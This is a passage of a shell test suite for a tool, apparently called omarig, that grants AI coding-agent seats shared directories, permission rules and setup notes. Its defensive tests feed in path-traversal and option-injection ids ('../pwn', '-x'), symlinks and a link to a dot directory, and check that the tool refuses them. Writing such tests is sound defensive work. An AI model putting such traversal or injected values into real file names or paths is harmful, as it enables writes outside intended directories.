spec = yaml.safe_load(open(os.path.join(root, "rig.yaml")))
bad = []
for pod in spec["pods"]:
    for m in pod["members"]:
        seat = f"{pod['id']}-{m['id']}"
        entries = [f for f in ((m.get("startup") or {}).get("files") or []) if f.get("path") == f"shared-dirs/{seat}.md"]
        note = os.path.join(root, "shared-dirs", seat + ".md")
        wanted = m.get("runtime") in ("claude-code", "codex")
        if wanted != (len(entries) == 1 and os.path.isfile(note)):
            bad.append(f"{seat}: entry/note {'missing' if wanted else 'unexpected'}")
        if wanted and entries and (entries[0].get("delivery_hint") != "send_text" or entries[0].get("required") is not False):
            bad.append(f"{seat}: not a send_text note, optional")
print("notes: all ok" if not bad else "notes: " + "; ".join(bad))
PY
}
echo "  seat notes: each Claude or Codex seat gets its note with its directories, the others none"
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write
  - path: ~/work/reviews"
h rigs-up
NOTES_DIR="$WORK/home/.local/state/omarig/rigs/team-a/rigs/example-team"
expect "notes: every seat that should have one has it, and no other seat has one" '^notes: all ok$' <(notes_check "$NOTES_DIR")
expect "notes: the body names the seat in its first sentence" 'Setup note for dev-impl, no reply needed\. omarig gives dev-impl these directories' "$NOTES_DIR/shared-dirs/dev-impl.md"
# shellcheck disable=SC2088 # the ~ is text in the note, not a path
expect "notes: a Claude seat's note names both directories with their access" '~/work/specs \(read and write\)' <(cat "$NOTES_DIR"/shared-dirs/*.md)
# shellcheck disable=SC2088 # the ~ is text in the note, not a path
expect "notes: the read-only directory says so" '~/work/reviews \(read only, do not write there\)' <(cat "$NOTES_DIR"/shared-dirs/*.md)
expect "notes: the spec's startup entry is a send_text note" 'delivery_hint: send_text' "$NOTES_DIR/rig.yaml"
# Codex and another runtime: the Codex seats get a note, the pi seat gets none.
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write"
python3 - "$WORK/home/rigs/rigs/example-team/rig.yaml" <<'PY'
import sys, yaml
p = sys.argv[1]
spec = yaml.safe_load(open(p))
members = {m["id"]: m for pod in spec["pods"] for m in pod["members"]}
members["impl"]["runtime"] = "codex"
members["review"]["runtime"] = "pi"
members["req"]["runtime"] = "codex"
members["req"]["codex_permissions"] = {"sandbox": "read-only", "approval": "never"}
yaml.safe_dump(spec, open(p, "w"), sort_keys=False)
PY
h rigs-up
expect "notes, Codex: the Codex seats get a note, the pi seat none" '^notes: all ok$' <(notes_check "$NOTES_DIR")
# Restricted seat: its note names only the directories it is given.
cat >"$WORK/home/rigs/rigs.yaml" <<'YAML'
version: 1
vm_shared_dirs:
  - path: ~/work/specs
    access: read-write
  - path: ~/work/reviews
rigs:
  - name: team-a
    spec: rigs/example-team/rig.yaml
    seat_access:
      dev.impl:
        - path: ~/work/specs
YAML
h rigs-up
# shellcheck disable=SC2088 # the ~ is text in the note, not a path
expect_not "notes, restricted seat: its note has no reviews directory" '~/work/reviews' "$NOTES_DIR/shared-dirs/dev-impl.md"
# shellcheck disable=SC2088 # the ~ is text in the note, not a path
expect "notes, restricted seat: its note keeps the specs directory" '~/work/specs' "$NOTES_DIR/shared-dirs/dev-impl.md"
# shellcheck disable=SC2088 # the ~ is text in the note, not a path
expect "notes, not restricted: the other seats keep both" '~/work/reviews' "$NOTES_DIR/shared-dirs/spec-req.md"
# Two seats in one working directory: each has its own note and startup path, so nothing overwrites.
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write"
python3 - "$WORK/home/rigs/rigs/example-team/rig.yaml" <<'PY'
import sys, yaml
p = sys.argv[1]
spec = yaml.safe_load(open(p))
members = {m["id"]: m for pod in spec["pods"] for m in pod["members"]}
for name in ("impl", "req"):
    members[name]["cwd"] = "~/work/one-shared-cwd"
yaml.safe_dump(spec, open(p, "w"), sort_keys=False)
PY
h rigs-up
expect "shared cwd: both seats get a note" '^notes: all ok$' <(notes_check "$NOTES_DIR")
expect "shared cwd: each note names its own seat" '^# Shared directories for dev-impl' "$NOTES_DIR/shared-dirs/dev-impl.md"
expect "shared cwd: the other seat's note names that seat" '^# Shared directories for spec-req' "$NOTES_DIR/shared-dirs/spec-req.md"
expect_not "shared cwd: a note does not name the other seat" 'spec-req' "$NOTES_DIR/shared-dirs/dev-impl.md"
# Removed: the next run has no list, so the staged copy has no notes and no startup entries.
shared_rigs ""
h rigs-up
if [ ! -e "$NOTES_DIR/shared-dirs" ] && ! grep -q "shared-dirs/" "$NOTES_DIR/rig.yaml"; then
  PASS=$((PASS + 1)); echo "  ok    notes, removed: no note and no startup entry remain"
else FAIL=$((FAIL + 1)); echo "  FAIL  notes, removed: no note and no startup entry remain"; fi
# Existing rigs: the staged note of each seat with an entry is rewritten when the list changes (the next
# fresh start delivers it); a seat with no entry is named and gets none; the team repo is never written.
write_rigs_yaml() {
  cat >"$WORK/home/rigs/rigs.yaml"
}
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write"
h rigs-up
write_rigs_yaml <<'YAML'
version: 1
vm_shared_dirs:
  - path: ~/work/specs
    access: read-write
  - path: ~/work/reviews
rigs:
  - name: team-a
    spec: rigs/example-team/rig.yaml
YAML
export TEAM_STOPPED=1
h rigs-up
# shellcheck disable=SC2088 # the ~ is text in the note, not a path
expect "existing rig, list changed: the seat's staged note is rewritten" '~/work/reviews \(read only' "$NOTES_DIR/shared-dirs/dev-impl.md"
expect "existing rig, list changed: the message says when the text arrives" 'Note: dev-impl@team-a: its shared-directory note is updated in the staged copy\. It reads the new text at its next fresh start, which starts a blank conversation\.'
expect "existing rig, list changed: the restart note says the permissions apply at the next launch" 'the permissions apply at its next launch'
# A stopped rig that rigs.yaml lists is restored with --existing, never launched again from its spec.
expect "existing rig, listed and stopped: restored with rig up --existing" '^rig up team-a --existing' "$CALLS"
expect_not "existing rig, listed and stopped: not launched from the spec" '^rig up .* --name team-a' "$CALLS"
# A second run with the same list rewrites nothing and says nothing about the staged copy.
h rigs-up
expect_not "existing rig, same list again: no note is updated" 'updated in the staged copy' "$OUT"
expect_not "existing rig: the team repo gets no note" 'shared-dirs' "$WORK/home/rigs/rigs/example-team/rig.yaml"
if [ ! -e "$WORK/home/rigs/rigs/example-team/shared-dirs" ]; then PASS=$((PASS + 1)); echo "  ok    existing rig: nothing written into the team repo"
else FAIL=$((FAIL + 1)); echo "  FAIL  existing rig: nothing written into the team repo"; fi
# The list emptied: the seat's note now says it has no shared directories any more.
write_rigs_yaml <<'YAML'
version: 1
rigs:
  - name: team-a
    spec: rigs/example-team/rig.yaml
YAML
h rigs-up
expect "existing rig, list emptied: the note says the seat has no shared directories any more" 'omarig gives dev-impl no shared directories any more' "$NOTES_DIR/shared-dirs/dev-impl.md"
unset TEAM_STOPPED
echo "  existing rigs: the notes are never written through a symlink in the staged copy (A27)"
# notes_rig: team-a launched with ~/work/specs (so its seats have notes), then the list gains ~/work/reviews.
notes_rig() {
  shared_rigs "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write"
  h rigs-up
  rm -rf "$WORK/elsewhere-dir" && mkdir -p "$WORK/elsewhere-dir"
}
# notes_rig_changed: the list with ~/work/reviews added, for the existing (stopped) rig.
notes_rig_changed() {
  printf 'version: 1\nshared_dirs:\n  - path: ~/work/specs\n    access: read-write\n  - path: ~/work/reviews\nrigs:\n  - name: team-a\n    spec: rigs/example-team/rig.yaml\n' >"$WORK/home/rigs/rigs.yaml"
  TEAM_STOPPED=1 h rigs-up
}
notes_rig && rmdir "$WORK/elsewhere-dir" && mv "$NOTES_DIR" "$WORK/elsewhere-dir" && ln -s "$WORK/elsewhere-dir" "$NOTES_DIR"
(cd "$WORK/elsewhere-dir" && find . -printf '%p %s\n' | sort) >"$WORK/elsewhere-dir-before"
notes_rig_changed
expect "existing rig, staged spec behind a symlink: the notes refresh refuses" \
  'rig team-a: its spec rigs/example-team/rig\.yaml is reached through a symbolic link'
expect "existing rig, staged spec behind a symlink: no note written there" '^ok$' \
  <((cd "$WORK/elsewhere-dir" && find . -printf '%p %s\n' | sort) | cmp -s - "$WORK/elsewhere-dir-before" && echo ok)
expect_not "existing rig, staged spec behind a symlink: not restored" '^rig up team-a' "$CALLS"
# Without a record, launched_state reads the staged spec first; the notes refresh's check still stops the run
# before any call or state (OMARIG-81 next to OMARIG-83).
notes_rig && rm -f "$WORK/home/.local/state/omarig/shared-dirs/team-a.json"
rmdir "$WORK/elsewhere-dir" && mv "$NOTES_DIR" "$WORK/elsewhere-dir" && ln -s "$WORK/elsewhere-dir" "$NOTES_DIR"
notes_rig_changed
expect "no record, staged spec behind a symlink: refused" \
  'rig team-a: its spec rigs/example-team/rig\.yaml is reached through a symbolic link'
expect_not "no record, staged spec behind a symlink: no set-permissions call" '^rig seat set-permissions' "$CALLS"
expect "no record, staged spec behind a symlink: no record written" '^ok$' \
  <([ ! -e "$WORK/home/.local/state/omarig/shared-dirs/team-a.json" ] && echo ok)
notes_rig && rm -rf "$NOTES_DIR/shared-dirs" && ln -s "$WORK/elsewhere-dir" "$NOTES_DIR/shared-dirs"
notes_rig_changed
expect "existing rig, the staged notes folder a symlink: refused" \
  'rig team-a: there is a symbolic link named shared-dirs beside its staged spec.*`omarig rig down team-a --delete` first'
expect "existing rig, the staged notes folder a symlink: nothing written through it" '^ok$' \
  <([ -z "$(ls -A "$WORK/elsewhere-dir")" ] && echo ok)
notes_rig && rm "$NOTES_DIR/shared-dirs/dev-impl.md" && ln -s "$WORK/elsewhere-dir/note.md" "$NOTES_DIR/shared-dirs/dev-impl.md"
notes_rig_changed
# shellcheck disable=SC2088 # the ~ is text in the note, not a path
expect "existing rig, a seat's staged note a symlink: replaced by the new note" '^ok$' \
  <(f="$NOTES_DIR/shared-dirs/dev-impl.md" && [ -f "$f" ] && [ ! -L "$f" ] && grep -q '~/work/reviews (read only' "$f" && echo ok)
expect "existing rig, a seat's staged note a symlink: nothing written through it" '^ok$' \
  <([ -z "$(ls -A "$WORK/elsewhere-dir")" ] && echo ok)
rm -rf "$WORK/elsewhere-dir" "$WORK/elsewhere-dir-before"
# A seat launched before its directories were set has no entry: it is named, and gets no note.
shared_rigs ""
h rigs-up
write_rigs_yaml <<'YAML'
version: 1
vm_shared_dirs:
  - path: ~/work/specs
    access: read-write
rigs:
  - name: team-a
    spec: rigs/example-team/rig.yaml
YAML
export TEAM_STOPPED=1
h rigs-up
expect "existing rig without an entry: the seat is named, with no note for now" 'Note: dev-impl@team-a: it has no shared-directory note .* gets the note only when the rig is created again'
if [ ! -e "$NOTES_DIR/shared-dirs" ]; then PASS=$((PASS + 1)); echo "  ok    existing rig without an entry: no note file is written"
else FAIL=$((FAIL + 1)); echo "  FAIL  existing rig without an entry: no note file is written"; fi
unset TEAM_STOPPED

echo "  document folders (OMARIG-100): the docs flag, the note's marker and paragraph"
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "docs: a quoted word refused" "  - path: ~/work/specs
    docs: \"yes\"" 'entry 1: docs must be true or false'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "docs: a number refused" "  - path: ~/work/specs
    docs: 1" 'entry 1: docs must be true or false'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "docs: true doesn't open a dot directory" "  - path: ~/work/.hidden
    docs: true" 'no part of the path may start with'
bad_entry "docs: true doesn't open the home itself" "  - path: $WORK/home
    docs: true" 'strictly below your home directory'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "docs: true doesn't open a symlink to a dot directory" "  - path: ~/work/sshlink
    docs: true" 'reached through a dot directory'
# shellcheck disable=SC2088 # the ~ is YAML text that omarig expands, not a shell tilde
bad_entry "an unknown key: the message names docs" "  - path: ~/work/specs
    doc: true" 'unknown key; allowed: path, access, docs'
shared_rigs ""
write_rigs_yaml <<'YAML'
version: 1
vm_shared_dirs:
  - path: ~/work/specs
    access: read-write
    docs: true
rigs:
  - name: team-a
    spec: rigs/example-team/rig.yaml
    seat_access:
      dev.impl:
        - path: ~/work/specs
          docs: false
YAML
h rigs-up
expect "docs on a seat's entry: refused, names the entry and the team's entry" \
  'rig team-a, seat dev.impl, entry 1: `docs` belongs on the team.s vm_shared_dirs or rig_shared_dirs entry for this directory'
expect_not "docs on a seat's entry: no traceback" 'Traceback'
expect_not "docs on a seat's entry: nothing started" '^rig up' "$CALLS"
# note_golden <seat>: the note of a seat with ~/work/specs (read-write) and ~/work/reviews (read) and no
# document folder, as it was before OMARIG-100.
note_golden() {
  printf '%s\n' "# Shared directories for $1 (from omarig)" "" \
    "Setup note for $1, no reply needed. omarig gives $1 these directories; work in them without asking for permission:" "" \
    "- ~/work/specs (read and write)" "- ~/work/reviews (read only, do not write there)" "" \
    "Use them for the files your work needs (specs, reviews, notes) instead of asking for a path each time." \
    "Anything outside this list still needs approval."
}
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write
  - path: ~/work/reviews"
h rigs-up
expect "no docs: the note is the one before, byte for byte" '^ok$' <(note_golden dev-impl | cmp -s - "$NOTES_DIR/shared-dirs/dev-impl.md" && echo ok)
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write
    docs: false
  - path: ~/work/reviews
    docs: false"
h rigs-up
expect "docs: false: the same note, byte for byte" '^ok$' <(note_golden spec-req | cmp -s - "$NOTES_DIR/shared-dirs/spec-req.md" && echo ok)
mkdir -p "$WORK/home/work/notes"
write_rigs_yaml <<'YAML'
version: 1
vm_shared_dirs:
  - path: ~/work/specs
    access: read-write
    docs: true
  - path: ~/work/reviews
    docs: true
  - path: ~/work/notes
rigs:
  - name: team-a
    spec: rigs/example-team/rig.yaml
    seat_access:
      dev.impl:
        - path: ~/work/notes
      dev.review:
        - path: ~/work/specs
          access: read
YAML
rm -rf "$WORK/home/.local/state/omarig"
h rigs-up
N="$NOTES_DIR/shared-dirs"
expect_lit "docs, read-write: the line has the marker" '- ~/work/specs (read and write; the person you work for reads this folder)' "$N/spec-req.md"
expect_lit "docs, read only: the line has the marker" '- ~/work/reviews (read only, do not write there; the person you work for reads this folder)' "$N/spec-req.md"
expect_lit "no docs: that line has none" '- ~/work/notes (read only, do not write there)' "$N/spec-req.md"
expect "docs: the paragraph once, before the closing lines" '^ok$' <(python3 -c '
import sys
t = open(sys.argv[1]).read()
p = "The folders marked \"the person you work for reads this folder\" are where your documents go"
print("ok" if t.count(p) == 1 and t.index(p) < t.index("Use them for the files") else "no")' "$N/spec-req.md")
expect "docs: the paragraph says no secrets go there" 'Never put a secret or a credential in these folders\.$' "$N/spec-req.md"
expect "docs, a seat restricted to a read-only copy: the team's flag follows" \
  'the person you work for reads this folder\)$' "$N/dev-review.md"
# shellcheck disable=SC2088 # the ~ is text in the note, not a path
expect_not "docs, a seat without the folder: its note doesn't name it" '~/work/(specs|reviews)' "$N/dev-impl.md"
expect_not "docs, a seat without any document folder: no marker, no paragraph" 'the person you work for reads' "$N/dev-impl.md"
echo "  document folders: a docs change alone is a note change, not a permission change"
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write"
h rigs-up
STATE_SD="$WORK/home/.local/state/omarig/shared-dirs/team-a.json"
cp "$STATE_SD" "$WORK/state-before.json"
staged team-a >"$WORK/staged-before.txt"
shared_rigs_keep "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write
    docs: true"
TEAM_STOPPED=1 h rigs-up
expect "docs flipped: the staged note is updated, with the existing message" \
  'Note: dev-impl@team-a: its shared-directory note is updated in the staged copy\.'
expect_not "docs flipped: no permission change is reported" 'permissions apply at its next launch|vm_shared_dirs changed'
expect "docs flipped: the permission record is unchanged" '^ok$' <(cmp -s "$STATE_SD" "$WORK/state-before.json" && echo ok)
expect "docs flipped: the staged permissions are unchanged" '^ok$' <(staged team-a | cmp -s - "$WORK/staged-before.txt" && echo ok)
expect "docs flipped: the new note has the marker" 'the person you work for reads this folder' "$NOTES_DIR/shared-dirs/dev-impl.md"
expect_not "docs flipped: no set-permissions call" '^rig seat set-permissions' "$CALLS"
expect "docs flipped: nothing written into the team repo" '^ok$' <([ ! -e "$WORK/home/rigs/rigs/example-team/shared-dirs" ] && echo ok)
rm -f "$WORK/state-before.json" "$WORK/staged-before.txt"

echo "  translation: Claude rules for the example team (the staged spec)"
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write
  - path: ~/work/reviews
    access: read"
h rigs-up
expect "staged spec: the team rig is launched" 'rig up .*team-a' "$CALLS"
expect_lit "read-write: allow Read on the absolute path, in the // form" "Read(/$WORK/home/work/specs/**)" "$WORK/home/.local/state/omarig/rigs/team-a/rigs/example-team/rig.yaml"
expect_lit "read-write: allow Edit too" "Edit(/$WORK/home/work/specs/**)" "$WORK/home/.local/state/omarig/rigs/team-a/rigs/example-team/rig.yaml"
expect_lit "read: deny Edit" "Edit(/$WORK/home/work/reviews/**)" "$WORK/home/.local/state/omarig/rigs/team-a/rigs/example-team/rig.yaml"
staged team-a >"$WORK/staged.txt"
python3 - "$WORK/staged.txt" "$WORK/home/work" <<'PY' >"$WORK/check.txt"
import json, sys
home = sys.argv[2]
rows = [json.loads(l) for l in open(sys.argv[1])]
ok = True
for r in rows:
    c = r["claude"] or {}
    allow, deny = c.get("allow", []), c.get("deny", [])
    if r["runtime"] != "claude-code":
        ok = False
    if f"Read(/{home}/specs/**)" not in allow or f"Edit(/{home}/specs/**)" not in allow:
        ok = False
    if f"Read(/{home}/reviews/**)" not in allow or f"Edit(/{home}/reviews/**)" not in deny:
        ok = False
    if f"Edit(/{home}/reviews/**)" in allow:
        ok = False
print("every seat: read-write and read rules as specified" if ok else "rules differ: " + json.dumps(rows))
PY
expect "every member gets both directories" '^every seat: read-write and read rules as specified$' "$WORK/check.txt"
expect "rules keep the spec's shape: allow and deny lists" 'exit=0'

echo "  inherit and restrict"
# Own rules stay (merged, no duplicates); a seat with its own deny is kept.
shared_rigs "vm_shared_dirs: []"
cat >"$WORK/home/rigs/rigs.yaml" <<YAML
version: 1
vm_shared_dirs:
  - path: ~/work/specs
    access: read-write
  - path: ~/work/reviews
    access: read
rigs:
  - name: team-a
    spec: rigs/example-team/rig.yaml
    seat_access:
      orch.lead: []
      spec.req:
        - path: ~/work/reviews
YAML
h rigs-up
expect "restrict: a seat with [] gets no shared directories" 'rig up .*team-a' "$CALLS"
staged team-a >"$WORK/staged.txt"
python3 - "$WORK/staged.txt" "$WORK/home/work" <<'PY' >"$WORK/check.txt"
import json, sys
home = sys.argv[2]
rows = {json.loads(l)["seat"]: json.loads(l) for l in open(sys.argv[1])}
lead = rows["orch-lead"]["claude"]
req = rows["spec-req"]["claude"]
impl = rows["dev-impl"]["claude"]
ok = (lead is None and req is not None and f"Read(/{home}/reviews/**)" in req["allow"]
      and f"Read(/{home}/specs/**)" not in req["allow"] and f"Read(/{home}/specs/**)" in impl["allow"])
print("restricted as specified" if ok else "wrong: " + json.dumps(rows, sort_keys=True))
PY
expect "restrict: the lead gets nothing, the requirements seat only reviews, the implementer both" '^restricted as specified$' "$WORK/check.txt"
cat >"$WORK/home/rigs/rigs.yaml" <<YAML
version: 1
vm_shared_dirs:
  - path: ~/work/specs
    access: read-write
rigs:
  - name: team-a
    spec: rigs/example-team/rig.yaml
    seat_access:
      spec.req:
        - path: ~/work/other
YAML
h rigs-up
expect "restrict: a path the team doesn't list refused" 'not in the team.s vm_shared_dirs'
cat >"$WORK/home/rigs/rigs.yaml" <<YAML
version: 1
vm_shared_dirs:
  - path: ~/work/reviews
    access: read
rigs:
  - name: team-a
    spec: rigs/example-team/rig.yaml
    seat_access:
      spec.req:
        - path: ~/work/reviews
          access: read-write
YAML
h rigs-up
expect "restrict: a seat can't raise access" "can't raise its access"
cat >"$WORK/home/rigs/rigs.yaml" <<YAML
version: 1
vm_shared_dirs:
  - path: ~/work/specs
rigs:
  - name: team-a
    spec: rigs/example-team/rig.yaml
    seat_access:
      nope.x: []
YAML
h rigs-up
expect "restrict: a seat key the spec doesn't have refused" 'no seat of rigs/example-team/rig.yaml'

echo "  translation: Codex envelopes, and the other runtimes"
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write"
python3 - "$WORK/home/rigs/rigs/example-team/rig.yaml" <<'PY'
import sys, yaml
p = sys.argv[1]
spec = yaml.safe_load(open(p))
members = {m["id"]: m for pod in spec["pods"] for m in pod["members"]}
members["impl"]["runtime"] = "codex"
members["review"]["runtime"] = "pi"
members["req"]["runtime"] = "codex"
members["req"]["codex_permissions"] = {"sandbox": "read-only", "approval": "never"}
yaml.safe_dump(spec, open(p, "w"), sort_keys=False)
PY
h rigs-up
expect "codex without an envelope: workspace-write with the writable root" 'rig up .*team-a' "$CALLS"
staged team-a >"$WORK/staged.txt"
python3 - "$WORK/staged.txt" "$WORK/home/work" <<'PY' >"$WORK/check.txt"
import json, sys
home = sys.argv[2]
rows = {json.loads(l)["seat"]: json.loads(l) for l in open(sys.argv[1])}
impl = rows["dev-impl"]["codex"]
req = rows["spec-req"]["codex"]
review = rows["dev-review"]
ok = (impl == {"sandbox": "workspace-write", "approval": "on-request", "network_access": False,
               "writable_roots": [f"{home}/specs"]}
      and req == {"sandbox": "read-only", "approval": "never"}
      and review["claude"] is None and review["codex"] is None)
print("codex as specified" if ok else "codex differs: " + json.dumps(rows, sort_keys=True))
PY
expect "codex: envelope for the implementer, read-only envelope kept, other runtime untouched" '^codex as specified$' "$WORK/check.txt"
expect "other runtimes: one note line names the seat" 'vm_shared_dirs apply to Claude Code and Codex seats only; not to: dev-review'

echo "  --example: the team home's directories, nothing else"
h rigs-up --example
expect "--example: starts" 'rig up .*example-team' "$CALLS"
expect_not "--example: no vm_shared_dirs note" 'vm_shared_dirs'
if grep -q 'codex_permissions' "$WORK/home/.local/state/omarig/rigs/example-team/rigs/example-team/rig.yaml" \
   || ! grep -q 'claude_permissions' "$WORK/home/.local/state/omarig/rigs/example-team/rigs/example-team/rig.yaml"; then
  FAIL=$((FAIL + 1)); echo "  FAIL  --example: the staged spec has the team home's Claude rules, no Codex envelope"
else PASS=$((PASS + 1)); echo "  ok    --example: the staged spec has the team home's Claude rules, no Codex envelope"; fi

echo "  existing rigs: changed permissions reach the seats, once"
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write"
export TEAM_STOPPED=1
h rigs-up
expect "existing rig: the seats get their rules" 'rig seat set-permissions dev-impl@team-a --rules ' "$CALLS"
expect "existing rig: each Claude seat, by its name" 'rig seat set-permissions spec-req@team-a --rules ' "$CALLS"
expect "existing rig: the change is applied before the rig comes back" 'seat set-permissions' <(sed -n '1,/rig up team-a --existing/p' "$CALLS")
expect "existing rig: a restart note, once" 'vm_shared_dirs changed for team-a: the permissions apply at its next launch'
if [ -f "$WORK/home/.local/state/omarig/shared-dirs/team-a.json" ]; then PASS=$((PASS + 1)); echo "  ok    existing rig: state recorded"
else FAIL=$((FAIL + 1)); echo "  FAIL  existing rig: state recorded"; fi
h rigs-up
expect_not "existing rig: a second run calls nothing for the seats" 'seat set-permissions' "$CALLS"
expect_not "existing rig: a second run prints no restart note" 'vm_shared_dirs changed'
rm -f "$WORK/home/.local/state/omarig/shared-dirs/team-a.json"
SP_FAIL=1 h rigs-up
expect "a failing set-permissions: stops with a message, non-zero" 'vm_shared_dirs not applied: team-a'
expect_not "a failing set-permissions: no state recorded" 'exit=0' "$OUT"
if [ ! -f "$WORK/home/.local/state/omarig/shared-dirs/team-a.json" ]; then PASS=$((PASS + 1)); echo "  ok    a failing call leaves no state"
else FAIL=$((FAIL + 1)); echo "  FAIL  a failing call leaves no state"; fi
unset SP_FAIL
h rigs-up
expect "a retry after the failure applies again" 'vm_shared_dirs changed for team-a'
printf 'version: 1\nshared_dirs: []\nrigs:\n  - name: team-a\n    spec: rigs/example-team/rig.yaml\n' >"$WORK/home/rigs/rigs.yaml"
export TEAM_STOPPED=1
h rigs-up
expect "a removed directory (empty list): the rules are revoked" 'rig seat set-permissions spec-req@team-a --rules ' "$CALLS"
unset TEAM_STOPPED

echo "  running rigs: the state is written at launch, and nothing is called without a change (OMARIG-81)"
STATE_A="$WORK/home/.local/state/omarig/shared-dirs/team-a.json"
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write"
h rigs-up
expect "launch: the rig starts from its staged spec" 'rig up .*team-a' "$CALLS"
expect "launch: the seats get the state of their directories (AC1)" '"dev-impl@team-a": \["claude"' "$STATE_A"
expect "launch: the state holds the directory" '/work/specs/\*\*' "$STATE_A"
expect_not "launch: no seat call, the spec carries the rules" 'seat set-permissions' "$CALLS"
export TEAM_RUNNING=1
h rigs-up
expect "running, unchanged: skipped" 'team-a: already running, skipped'
expect_not "running, unchanged: no seat call (AC2)" 'seat set-permissions' "$CALLS"
expect_not "running, unchanged: no warning (AC2)" 'WARNING|not applied|not fully started'
expect "running, unchanged: all rigs are running" 'All rigs from rigs.yaml are running'
shared_rigs_keep "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write
  - path: ~/work/reviews"
h rigs-up
expect "running, changed: the seats get their rules, with --operator (AC3)" 'rig seat set-permissions dev-impl@team-a --rules .* --operator omarig' "$CALLS"
expect "running, changed: the message says when it applies (AC3)" 'vm_shared_dirs changed for team-a: the permissions apply at its next launch'
expect_not "running, changed: no warning" 'WARNING|not applied|not fully started'
expect "running, changed: exit 0" '^exit=0$'
expect "running, changed: the state has the new directory" '/work/reviews/\*\*' "$STATE_A"
h rigs-up
expect_not "running, after the change: nothing called again" 'seat set-permissions' "$CALLS"
shared_rigs_keep "vm_shared_dirs:
  - path: ~/work/specs"
SP_FAIL=1 h rigs-up
expect "a failing call: the message names vm_shared_dirs (AC4)" 'vm_shared_dirs not applied: team-a'
expect_not "a failing call: the rig is not called unstarted (AC4)" 'not fully started'
unset SP_FAIL
h rigs-up
expect "after the failure: the next run applies it" 'vm_shared_dirs changed for team-a'
expect_not "after the failure: no warning" 'WARNING|not applied'

echo "  running rigs without a state file: the staged spec is the baseline (OMARIG-75, AC5)"
unset TEAM_RUNNING
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write
  - path: ~/work/reviews"
h rigs-up
rm -f "$STATE_A"
export TEAM_RUNNING=1
h rigs-up
expect_not "no state file, unchanged: no seat call" 'seat set-permissions' "$CALLS"
expect_not "no state file, unchanged: no warning" 'WARNING|not applied|vm_shared_dirs changed'
expect "no state file, unchanged: the baseline is recorded" '"spec-req@team-a": \["claude"' "$STATE_A"
rm -f "$STATE_A"
shared_rigs_keep "vm_shared_dirs:
  - path: ~/work/specs
    access: read-write"
h rigs-up
expect "no state file, changed: the changed seats are called" 'rig seat set-permissions spec-req@team-a --rules .* --operator omarig' "$CALLS"
expect_not "no state file, changed: no warning" 'WARNING|not applied'
expect_not "no state file, changed: the state no longer has the removed directory" '/work/reviews/' "$STATE_A"
unset TEAM_RUNNING
shared_rigs ""
mkdir -p "$(dirname "$STATE_A")" && echo '{"old@team-a": ["claude", {}]}' >"$STATE_A"
h rigs-up
if [ ! -e "$STATE_A" ]; then PASS=$((PASS + 1)); echo "  ok    launch without a list: an old state file is removed"
else FAIL=$((FAIL + 1)); echo "  FAIL  launch without a list: an old state file is removed"; fi

echo "  existing rigs: nothing restaged without a list, and bad files stop with one message"
# No vm_shared_dirs and no state: an existing rig is left alone (its staged folder keeps its files).
shared_rigs ""
mkdir -p "$WORK/home/.local/state/omarig/rigs/team-a" && echo keep >"$WORK/home/.local/state/omarig/rigs/team-a/marker"
export TEAM_STOPPED=1
h rigs-up
expect_not "no list, no state: the existing rig gets no seat call" 'seat set-permissions' "$CALLS"
if [ -f "$WORK/home/.local/state/omarig/rigs/team-a/marker" ]; then PASS=$((PASS + 1)); echo "  ok    no list, no state: the staged folder is not replaced"
else FAIL=$((FAIL + 1)); echo "  FAIL  no list, no state: the staged folder is not replaced"; fi
# The same team, with a spec that doesn't parse: nothing is read or applied, so no error for an existing rig.
printf 'pods: [\n  - id: [\n' >"$WORK/home/rigs/rigs/example-team/rig.yaml"
h rigs-up
expect "no list, no state, broken spec: the existing rig still comes back" 'rig up team-a --existing' "$CALLS"
expect_not "no list, no state, broken spec: no error" "can't be read|Traceback|is not a mapping"
# A spec that isn't YAML, one that is empty, and a damaged state file: one message each, no traceback.
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs"
printf 'pods: [\n  - id: [\n' >"$WORK/home/rigs/rigs/example-team/rig.yaml"
h rigs-up
expect "a spec that isn't YAML: one message" "rig spec .*can't be read: ParserError|can't be read: YAMLError"
expect_not "a spec that isn't YAML: no traceback" 'Traceback'
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs"
: >"$WORK/home/rigs/rigs/example-team/rig.yaml"
h rigs-up
expect "an empty spec: one message" 'is not a mapping'
expect_not "an empty spec: no traceback" 'Traceback'
shared_rigs "vm_shared_dirs:
  - path: ~/work/specs"
mkdir -p "$WORK/home/.local/state/omarig/shared-dirs" && echo '{not json' >"$WORK/home/.local/state/omarig/shared-dirs/team-a.json"
h rigs-up
expect "a damaged state file: one message that names it" 'not a valid record of the applied shared directories'
expect_not "a damaged state file: no traceback" 'Traceback'
expect_not "a damaged state file: no seat call" 'seat set-permissions' "$CALLS"
# Ids in the spec become seat names and file names: a path or an option in one is refused.
for bad_id in "../pwn" "-x"; do
  shared_rigs "vm_shared_dirs:
  - path: ~/work/specs"
  python3 - "$WORK/home/rigs/rigs/example-team/rig.yaml" "$bad_id" <<'PY'
import sys, yaml
p, bad = sys.argv[1], sys.argv[2]
spec = yaml.safe_load(open(p))
spec["pods"][0]["id"] = bad
yaml.safe_dump(spec, open(p, "w"), sort_keys=False)
PY
  h rigs-up
  expect "a pod id outside the plain names is refused: $bad_id" 'may use only letters, digits'
